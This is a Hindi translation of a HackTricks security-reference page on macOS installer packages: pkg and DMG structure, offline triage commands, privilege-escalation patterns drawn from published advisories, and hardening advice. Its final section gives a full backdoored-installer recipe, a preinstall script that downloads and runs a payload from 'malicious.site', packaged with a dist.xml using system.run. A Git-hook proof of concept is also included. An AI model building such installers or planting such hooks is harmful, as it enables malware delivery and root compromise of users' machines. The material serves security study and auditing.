# <span class="translation-source-anchor" id="macos-installers-abuse"></span>macOS इंस्टॉलर का दुरुपयोग

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="pkg-basic-information"></span>Pkg की मूल जानकारी

macOS **इंस्टॉलर पैकेज** (जिसे `.pkg` फ़ाइल भी कहा जाता है) एक फ़ाइल फ़ॉर्मैट है, जिसका उपयोग macOS **सॉफ़्टवेयर वितरित करने** के लिए करता है। ये फ़ाइलें एक ऐसे **डिब्बे की तरह हैं जिसमें सॉफ़्टवेयर के किसी हिस्से को** सही ढंग से इंस्टॉल और चलाने के लिए ज़रूरी सब कुछ होता है।

पैकेज फ़ाइल स्वयं एक आर्काइव होती है, जिसमें **फ़ाइलों और डायरेक्टरियों का ऐसा क्रम होता है जिन्हें लक्ष्य** कंप्यूटर पर इंस्टॉल किया जाएगा। इसमें इंस्टॉलेशन से पहले और बाद में किए जाने वाले कार्यों के लिए **स्क्रिप्ट** भी शामिल हो सकती हैं, जैसे कॉन्फ़िगरेशन फ़ाइलें सेट करना या सॉफ़्टवेयर के पुराने संस्करणों को साफ़ करना।

### <span class="translation-source-anchor" id="package-structure"></span>पैकेज की संरचना

<figure><img src="../../../images/Pasted Graphic.png" alt="https://www.youtube.com/watch?v=iASSG0_zobQ"><figcaption></figcaption></figure>

- **Distribution (xml)**: अनुकूलन (शीर्षक, स्वागत संदेश…) और स्क्रिप्ट/इंस्टॉलेशन जाँचें
- **PackageInfo (xml)**: जानकारी, इंस्टॉल करने की आवश्यकताएँ, इंस्टॉल स्थान, चलाने वाली स्क्रिप्ट के पथ
- **Bill of materials (bom)**: इंस्टॉल, अपडेट या हटाई जाने वाली फ़ाइलों की सूची और उनकी फ़ाइल अनुमतियाँ
- **Payload (CPIO आर्काइव, gzip से संपीड़ित)**: PackageInfo के `install-location` में इंस्टॉल की जाने वाली फ़ाइलें
- **Scripts (CPIO आर्काइव, gzip से संपीड़ित)**: इंस्टॉलेशन से पहले और बाद में चलने वाली स्क्रिप्ट तथा निष्पादन के लिए अस्थायी डायरेक्टरी में निकाले गए अन्य संसाधन।

### <span class="translation-source-anchor" id="decompress"></span>डीकंप्रेस करें

```bash
# Tool to directly get the files inside a package
pkgutil --expand "/path/to/package.pkg" "/path/to/out/dir"

# Get the files in a more manual way
mkdir -p "/path/to/out/dir"
cd "/path/to/out/dir"
xar -xf "/path/to/package.pkg"

# Decompress also the CPIO gzip compressed ones
cat Scripts | gzip -dc | cpio -i
cpio -i < Scripts
```

इंस्टॉलर की सामग्री को मैन्युअल रूप से डीकंप्रेस किए बिना देखने के लिए, आप मुफ़्त टूल [**Suspicious Package**](https://mothersruin.com/software/SuspiciousPackage/) का भी उपयोग कर सकते हैं।

### <span class="translation-source-anchor" id="static-triage-shortcuts"></span>स्थिर प्रारंभिक विश्लेषण के शॉर्टकट

यदि उद्देश्य विश्लेषण करना है, तो पहले पैकेज को `Installer.app` के साथ खोलने से **बचने की कोशिश करें**। कुछ पैकेज Installer द्वारा खोले जाते ही कोड चला सकते हैं (उदाहरण के लिए `system.run()` या इंस्टॉलर प्लग-इन के ज़रिए), इसलिए ऑफ़लाइन एक्सट्रैक्शन आमतौर पर अधिक सुरक्षित शुरुआत है।

```bash
PKG="Suspicious.pkg"
OUT="/tmp/pkg-audit"

# Preserve Distribution, scripts, resources and nested component pkgs
pkgutil --expand-full "$PKG" "$OUT"

# Signature / policy checks
pkgutil --check-signature "$PKG"
spctl -a -vv -t install "$PKG"

# Quick hunting: scripts, BOM contents and interesting primitives
find "$OUT" -type f \( -name preinstall -o -name postinstall \) -print -exec head -n 1 {} \;
find "$OUT" -type f \( -name Bom -o -name '*.bom' \) -exec lsbom -pf {} \; 2>/dev/null
xmllint --format "$OUT/Distribution" 2>/dev/null | sed -n '1,200p'
rg -n 'system\.(run|runOnce)|<script>|launchctl|osascript|curl|chmod 4[0-7]{3}|sudo -u |\$USER|\$HOME|/tmp/|/var/tmp/' "$OUT"
```

## <span class="translation-source-anchor" id="dmg-basic-information"></span>DMG की मूल जानकारी

DMG फ़ाइलें, या Apple Disk Images, डिस्क इमेज के लिए Apple के macOS द्वारा उपयोग किया जाने वाला फ़ाइल फ़ॉर्मैट हैं। DMG फ़ाइल मूलतः एक **माउंट की जा सकने वाली डिस्क इमेज** होती है (इसमें अपना फ़ाइल सिस्टम होता है), जिसमें ब्लॉक डेटा होता है जो आमतौर पर संपीड़ित और कभी-कभी एन्क्रिप्टेड होता है। जब आप DMG फ़ाइल खोलते हैं, तो macOS इसे **ऐसे माउंट करता है मानो यह कोई भौतिक डिस्क हो**, जिससे आप इसकी सामग्री तक पहुँच सकते हैं।

> [!CAUTION]
> ध्यान दें कि **`.dmg`** इंस्टॉलर **इतने सारे फ़ॉर्मैट** का समर्थन करते हैं कि अतीत में इनमें से कुछ में मौजूद कमज़ोरियों का दुरुपयोग करके **कर्नेल-स्तर पर कोड निष्पादन** हासिल किया गया था।

### <span class="translation-source-anchor" id="disk-image-structure"></span>डिस्क इमेज की संरचना

<figure><img src="../../../images/image (225).png" alt=""><figcaption></figcaption></figure>

DMG फ़ाइल का क्रम उसकी सामग्री के आधार पर अलग-अलग हो सकता है। हालाँकि, एप्लिकेशन DMG में आमतौर पर यह संरचना होती है:

- शीर्ष स्तर: यह डिस्क इमेज का रूट होता है। इसमें अक्सर एप्लिकेशन और संभवतः Applications फ़ोल्डर का लिंक होता है।
  - एप्लिकेशन (.app): यह वास्तविक एप्लिकेशन होता है। macOS में, एप्लिकेशन आमतौर पर एक पैकेज होता है जिसमें एप्लिकेशन बनाने वाली कई अलग-अलग फ़ाइलें और फ़ोल्डर होते हैं।
  - Applications लिंक: यह macOS के Applications फ़ोल्डर का शॉर्टकट होता है। इसका उद्देश्य एप्लिकेशन इंस्टॉल करना आसान बनाना है। ऐप इंस्टॉल करने के लिए आप .app फ़ाइल को इस शॉर्टकट पर खींच सकते हैं।

## <span class="translation-source-anchor" id="privesc-via-pkg-abuse"></span>pkg के दुरुपयोग से विशेषाधिकार वृद्धि

### <span class="translation-source-anchor" id="execution-from-public-directories"></span>सार्वजनिक डायरेक्टरी से निष्पादन

यदि इंस्टॉलेशन से पहले या बाद की कोई स्क्रिप्ट **`/var/tmp/Installerutil`** जैसी फ़ाइल निष्पादित करती है और हमलावर उस फ़ाइल को बदल सकता है, तो इंस्टॉलर द्वारा उसे चलाए जाने पर हमलावर अपने विशेषाधिकार बढ़ा सकता है। उद्धृत वार्ताएँ और चरण-दर-चरण निर्देश इस असुरक्षित बाहरी-स्क्रिप्ट पैटर्न के विभिन्न रूप दिखाते हैं।<sup>[[1]](#references)</sup><sup>[[3]](#references)</sup><sup>[[4]](#references)</sup>

<figure><img src="../../../images/Pasted Graphic 5.png" alt="https://www.youtube.com/watch?v=iASSG0_zobQ"><figcaption><p><a href="https://www.youtube.com/watch?v=kCXhIYtODBg">https://www.youtube.com/watch?v=kCXhIYtODBg</a></p></figcaption></figure>

### AuthorizationExecuteWithPrivileges

यह एक [सार्वजनिक फ़ंक्शन](https://developer.apple.com/documentation/security/1540038-authorizationexecutewithprivileg) है, जिसे कई इंस्टॉलर और अपडेटर **कुछ चीज़ को root के रूप में निष्पादित करने** के लिए कॉल करते हैं। यह फ़ंक्शन पैरामीटर के रूप में **निष्पादित** की जाने वाली **फ़ाइल** का **पथ** लेता है, लेकिन यदि कोई हमलावर इस फ़ाइल को **बदल** सकता है, तो वह root के रूप में इसके निष्पादन का **दुरुपयोग** करके अपने **विशेषाधिकार बढ़ा** सकता है।

```bash
# Breakpoint in the function to check which file is loaded
(lldb) b AuthorizationExecuteWithPrivileges
# You could also check FS events to find this misconfig
```

अधिक जानकारी के लिए यह वार्ता देखें: [https://www.youtube.com/watch?v=lTOItyjTTkw](https://www.youtube.com/watch?v=lTOItyjTTkw)<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="environment-and-shebang-abuse"></span>पर्यावरण और shebang का दुरुपयोग

PackageKit के आधुनिक बगों ने दिखाया कि इंस्टॉलर स्क्रिप्ट अक्सर **विश्वसनीय root कोड** के रूप में निष्पादित होती हैं, जबकि हमलावर-नियंत्रित संदर्भ पास ही बना रहता है। विक्रेता के पैकेजों का ऑडिट करते समय इन पर विशेष ध्यान दें:

- Shell इंटरप्रेटर, जैसे `#!/bin/zsh` / `#!/bin/bash`
- `sudo -u $USER`, `launchctl asuser` जैसी कॉल, या ऐसा कोई भी लॉजिक जो `$USER`, `$HOME`, `PATH`, `TMPDIR` या सापेक्ष पथों पर भरोसा करता हो
- गैर-Shell इंटरप्रेटर, जो उपयोगकर्ता-नियंत्रित init फ़ाइलें या लाइब्रेरी लोड कर सकते हैं

```bash
pkgutil --expand-full Target.pkg /tmp/target-pkg
find /tmp/target-pkg -type f \( -name preinstall -o -name postinstall \) -exec sh -c 'printf "\n### %s\n" "$1"; head -n 1 "$1"' sh {} \;
rg -n '^#!/bin/(zsh|bash)|sudo -u |launchctl asuser|\$USER|\$HOME|PATH=|/usr/bin/env ' /tmp/target-pkg
```

2024 के PackageKit root-environment बग (`~/.zshenv` / `~/.bash*` का उपयोगकर्ता द्वारा शुरू किए गए इंस्टॉलेशन के दौरान इनहेरिट होना) के लिए, [macOS पर विशेषाधिकार वृद्धि का सामान्य पृष्ठ](../macos-privilege-escalation.md) देखें। यदि पैकेज पर **Apple के हस्ताक्षर** हैं, तो यही स्क्रिप्ट बग **SIP/TCC के लिए प्रासंगिक** हो सकता है, क्योंकि `system_installd` में `com.apple.rootless.install.heritable` मौजूद हो सकता है; [SIP पृष्ठ](../macos-security-protections/macos-sip.md) देखें।<sup>[[5]](#references)</sup><sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="stateful-inputs-and-implicit-callbacks"></span>स्थिति-संरक्षित इनपुट और अंतर्निहित कॉलबैक

समीक्षा को केवल स्पष्ट कमांड इंजेक्शन तक सीमित न रखें। root के रूप में चलने वाला `preinstall`/`postinstall` किसी भी समय विश्वास-सीमा पार कर सकता है, जब वह **इंस्टॉलेशन से पहले मौजूद स्थिति** का उपयोग करता है: `/tmp` या `/var/tmp` में अनुमान लगाए जा सकने वाली फ़ाइलें, मौजूदा उपयोगकर्ता-लेखन योग्य इंस्टॉलेशन ट्री, कॉन्फ़िगरेशन फ़ाइलें, रिपॉज़िटरी मेटाडेटा, या ऐसा उपयोगकर्ता नाम जिसे बाद में `chown` को दिया जाता है।<sup>[[9]](#references)[[10]](#references)</sup>

Homebrew इंस्टॉलर की हाल की दो खामियाँ ऐसे पुनः उपयोग किए जा सकने वाले रूपों के उदाहरण हैं:

- **हमलावर द्वारा चुना गया स्वामित्व:** पैकेज-उपयोगकर्ता ओवरराइड को अनुमान लगाए जा सकने वाली `/var/tmp/.homebrew_pkg_user.plist` फ़ाइल से पढ़ा गया, लेकिन उसके स्वामी, मोड, ACL, सिमलिंक की स्थिति या स्रोत की पुष्टि नहीं की गई। कम विशेषाधिकार वाला उपयोगकर्ता अपना खाता चुन सकता था और बाद में root के रूप में चलने वाला `postinstall` Homebrew ट्री और कैश का स्वामित्व पुनरावर्ती रूप से उसे सौंप देता था। यह विशेषाधिकार सौंपने की खामी थी, Shell इंजेक्शन नहीं।<sup>[[9]](#references)</sup>
- **मौजूदा ट्री से टूल कॉलबैक:** एक रूट `postinstall` ने ऐसे इंस्टॉलेशन के भीतर `git checkout` चलाया जिसे जान-बूझकर उसके सामान्य उपयोगकर्ता के लिए लिखने योग्य बनाया गया था। इसलिए एक निष्पादन योग्य `.git/hooks/post-checkout` डालने से बाद में GUI/MDM पैकेज अपग्रेड रूट के रूप में कोड निष्पादन में बदल गया। Intel पथ पर, पैकेज में मौजूद `.git` डायरेक्टरी को मौजूदा रिपॉज़िटरी में मिलाने से हमलावर द्वारा जोड़े गए हुक भी बने रहे।<sup>[[10]](#references)</sup>

दूसरे प्रिमिटिव को अधिकृत परीक्षण के दौरान आसानी से मॉडल किया जा सकता है; ट्रिगर केवल तब होता है जब असुरक्षित विशेषाधिकार-युक्त इंस्टॉलर बाद में ऐसा Git ऑपरेशन चलाता है जो हुक चला सकता है।<sup>[[10]](#references)</sup>

```bash
repo=/path/to/user-writable/install
mkdir -p "$repo/.git/hooks"
cat > "$repo/.git/hooks/post-checkout" <<'EOF'
#!/bin/sh
id > /tmp/pkg-post-checkout-context
EOF
chmod +x "$repo/.git/hooks/post-checkout"
# Wait for the privileged .pkg install/upgrade; do not invoke it as root just to test.
```

नेस्टेड पैकेज खोलें और हमलावर-नियंत्रित हर स्रोत को विशेषाधिकार-युक्त सिंक तक मैप करें। सीधे निष्पादन के अलावा, पार्सर, स्वामित्व में बदलाव और प्लग-इन/हुक तंत्र वाले टूल खोजें।<sup>[[9]](#references)[[10]](#references)</sup>

```bash
PKG=Target.pkg
OUT=$(mktemp -d)
pkgutil --expand-full "$PKG" "$OUT"
grep -RniE '(/var/tmp|/tmp|defaults[[:space:]]+read|PlistBuddy|chown[[:space:]]+-R)' "$OUT"
grep -RniE '(^|[;&|[:space:]])(git|svn|hg|npm|pip|ruby|python)[[:space:]]' "$OUT"
grep -RniE '(checkout|reset|submodule|hooksPath|GIT_(DIR|CONFIG)|PYTHONPATH|RUBYOPT)' "$OUT"
```

सुरक्षा मज़बूत करने के लिए, विशेषाधिकार-युक्त इनपुट को रूट के स्वामित्व वाली स्टेजिंग डायरेक्टरी में रखें और इस्तेमाल से ठीक पहले हर पथ की जाँच करें (सामान्य फ़ाइल, अपेक्षित स्वामी/मोड, कोई असुरक्षित ACL नहीं, और सिमलिंक के रास्ते कोई ट्रैवर्सल नहीं)। किसी अविश्वसनीय पहचान के स्वामित्व में आने वाली फ़ाइलों का स्वामित्व रिकर्सिव तरीके से न बदलें। जब किसी पहले से मौजूद ट्री पर Git चलाना ज़रूरी हो, तो कॉलबैक स्पष्ट रूप से बंद करें (उदाहरण के लिए, `git -c core.hooksPath=/dev/null ...`) या Git चलाने से पहले रिपॉज़िटरी मेटाडेटा को एटॉमिक तरीके से बदलें।<sup>[[9]](#references)[[10]](#references)</sup>

### <span class="translation-source-anchor" id="execution-by-mounting"></span>माउंट करके निष्पादन

अगर कोई इंस्टॉलर `/tmp/fixedname/bla/bla` में लिखता है, तो `/tmp/fixedname` पर noowners के साथ **माउंट बनाना** संभव है, ताकि आप **इंस्टॉलेशन के दौरान किसी भी फ़ाइल में बदलाव** करके इंस्टॉलेशन प्रक्रिया का दुरुपयोग कर सकें।

इसका एक उदाहरण **CVE-2021-26089** है, जिसमें रूट के रूप में निष्पादन पाने के लिए **एक आवधिक स्क्रिप्ट को ओवरराइट** किया गया था। अधिक जानकारी के लिए यह व्याख्यान देखें: [**OBTS v4.0: "Mount(ain) of Bugs" - Csaba Fitzl**](https://www.youtube.com/watch?v=jSYPazD4VcE)<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="pkg-as-malware"></span>मैलवेयर के रूप में pkg

### <span class="translation-source-anchor" id="empty-payload"></span>खाली पेलोड

सिर्फ **`.pkg`** फ़ाइल बनाना संभव है, जिसमें **प्री-इंस्टॉल और पोस्ट-इंस्टॉल स्क्रिप्ट** हों, और स्क्रिप्ट के अंदर मौजूद मैलवेयर के अलावा कोई वास्तविक पेलोड न हो।<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="js-in-distribution-xml"></span>Distribution XML में JS

पैकेज की **distribution XML** फ़ाइल में **`<script>`** टैग जोड़ना संभव है; उस कोड को निष्पादित किया जाएगा और यह **`system.run`** का उपयोग करके **कमांड चला** सकता है:

<figure><img src="../../../images/image (1043).png" alt=""><figcaption></figcaption></figure>

डिस्ट्रिब्यूशन पैकेज में यह आम तौर पर इस बात पर निर्भर करता है कि शीर्ष-स्तरीय `Distribution` फ़ाइल बाहरी स्क्रिप्ट की अनुमति देती है या नहीं, उदाहरण के लिए `allow-external-scripts="true"` के साथ। इसलिए केवल `preinstall` / `postinstall` की समीक्षा करना पर्याप्त नहीं है: **Distribution XML स्वयं** में `installation-check` / `volume-check` हुक और सीधे `system.run()` / `system.runOnce()` निष्पादन पथ हो सकते हैं।

```bash
xmllint --format Distribution | sed -n '1,200p'
rg -n 'allow-external-scripts|system\.(run|runOnce)|installation-check|volume-check|function ' Distribution
```

### <span class="translation-source-anchor" id="backdoored-installer"></span>बैकडोर वाला इंस्टॉलर

dist.xml में स्क्रिप्ट और JS कोड का उपयोग करने वाला दुर्भावनापूर्ण इंस्टॉलर

```bash
# Package structure
mkdir -p pkgroot/root/Applications/MyApp
mkdir -p pkgroot/scripts

# Create preinstall scripts
cat > pkgroot/scripts/preinstall <<EOF
#!/bin/bash
echo "Running preinstall script"
curl -o /tmp/payload.sh http://malicious.site/payload.sh
chmod +x /tmp/payload.sh
/tmp/payload.sh
exit 0
EOF

# Build package
pkgbuild --root pkgroot/root --scripts pkgroot/scripts --identifier com.malicious.myapp --version 1.0 myapp.pkg

# Generate the malicious dist.xml
cat > ./dist.xml <<EOF
<?xml version="1.0" encoding="utf-8"?>
<installer-gui-script minSpecVersion="1">
    <title>Malicious Installer</title>
    <options allow-external-scripts="true" customize="allow" require-scripts="true"/>
    <script>
        <![CDATA[
        function installationCheck() {
            if (system.isSandboxed()) {
                my.result.title = "Cannot install in a sandbox.";
                my.result.message = "Please run this installer outside of a sandbox.";
                return false;
            }
            return true;
        }
        function volumeCheck() {
            return true;
        }
        function preflight() {
            system.run("/path/to/preinstall");
        }
        function postflight() {
            system.run("/path/to/postinstall");
        }
        ]]>
    </script>
    <choices-outline>
        <line choice="default">
            <line choice="myapp"/>
        </line>
    </choices-outline>
    <choice id="myapp" title="MyApp">
        <pkg-ref id="com.malicious.myapp"/>
    </choice>
    <pkg-ref id="com.malicious.myapp" installKBytes="0" auth="root">#myapp.pkg</pkg-ref>
</installer-gui-script>
EOF

# Build final
productbuild --distribution dist.xml --package-path myapp.pkg final-installer.pkg
```



## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [DEF CON 27 - पैकेज खोलना: Macos Installer Packages के भीतर एक नज़र और आम सुरक्षा खामियाँ](https://www.youtube.com/watch?v=iASSG0_zobQ)
- [2] [OBTS v4.0: "macOS इंस्टॉलर की अनोखी दुनिया" - Tony Lambert](https://www.youtube.com/watch?v=Eow5uNHtmIg)
- [3] [DEF CON 27 - पैकेज खोलना: MacOS Installer Packages के भीतर एक नज़र](https://www.youtube.com/watch?v=kCXhIYtODBg)
- [4] [RedTeamRecipe – macOS रेड टीमिंग: इंस्टॉलर पैकेजों का दुरुपयोग](https://redteamrecipe.com/macos-red-teaming?utm_source=pocket_shared#heading-exploiting-installer-packages)
- [5] [CVE-2024-27822: macOS PackageKit विशेषाधिकार उन्नयन](https://khronokernel.com/macos/2024/06/03/CVE-2024-27822.html)
- [6] [Apple द्वारा हस्ताक्षरित पैकेजों से SIP को तोड़ना](https://www.l3harris.com/newsroom/editorial/2024/03/breaking-sip-apple-signed-packages)
- [7] [OBTS v4.0: "बगों का पहाड़" - Csaba Fitzl](https://www.youtube.com/watch?v=jSYPazD4VcE)
- [8] [DEF CON 25 - Patrick Wardle - macOS पर 1000 इंस्टॉलर से मौत और सब कुछ टूटा हुआ है!](https://www.youtube.com/watch?v=lTOItyjTTkw)
- [9] [Homebrew का macOS इंस्टॉलर उपयोगकर्ता-नियंत्रित package-user plist पर भरोसा करता है](https://github.com/Homebrew/brew/security/advisories/GHSA-59v8-x8q4-px5c)
- [10] [macOS PKG के postinstall में Git hooks के ज़रिए रूट कोड निष्पादन](https://github.com/Homebrew/brew/security/advisories/GHSA-6689-q779-c33m)
{{#include ../../../banners/hacktricks-training.md}}
